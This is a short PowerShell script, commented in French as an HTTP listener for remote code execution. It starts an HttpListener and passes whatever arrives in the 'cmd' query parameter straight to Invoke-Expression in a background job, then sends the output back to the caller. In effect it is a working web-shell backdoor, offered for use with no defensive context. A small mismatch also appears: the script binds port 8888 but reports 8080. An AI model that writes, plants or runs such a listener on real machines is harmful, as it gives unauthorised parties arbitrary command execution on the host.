# Listener HTTP pour RCE
$listener = New-Object System.Net.HttpListener
$listener.Prefixes.Add("http://localhost:8888/")

try {
    $listener.Start()
    Write-Host "[+] Listener on :8080"
} catch {
    Write-Host "[-] Start failed"
    return
}

while ($listener.IsListening) {
    try {
        $context = $listener.GetContext()
    } catch {
        break
    }
    
    if (-not $context) { continue }
    
    $request  = $context.Request
    $response = $context.Response
    
    if ($request -and $response) {
        $cmd = $request.QueryString["cmd"]
        
        if ($cmd) {
            Write-Host "[+] Exec: $cmd"
            
            # Exécution en background
            $job = Start-Job -ScriptBlock {
                param($command)
                try {
                    $output = Invoke-Expression $command 2>&1 | Out-String
                    return $output
                } catch {
                    return $_.Exception.Message
                }
            } -ArgumentList $cmd
            
            # Attente courte pour la réponse
            Wait-Job $job -Timeout 5 | Out-Null
            $result = Receive-Job $job -ErrorAction SilentlyContinue
            Remove-Job $job -Force
            
            if (-not $result) { $result = "[Running in background]" }
            
            $buffer = [System.Text.Encoding]::UTF8.GetBytes($result)
        } else {
            $msg = "Usage: /?cmd=command"
            $buffer = [System.Text.Encoding]::UTF8.GetBytes($msg)
        }
        
        $response.ContentLength64 = $buffer.Length
        $response.OutputStream.Write($buffer, 0, $buffer.Length)
        $response.Close()
    }
}

$listener.Stop()
$listener.Close()
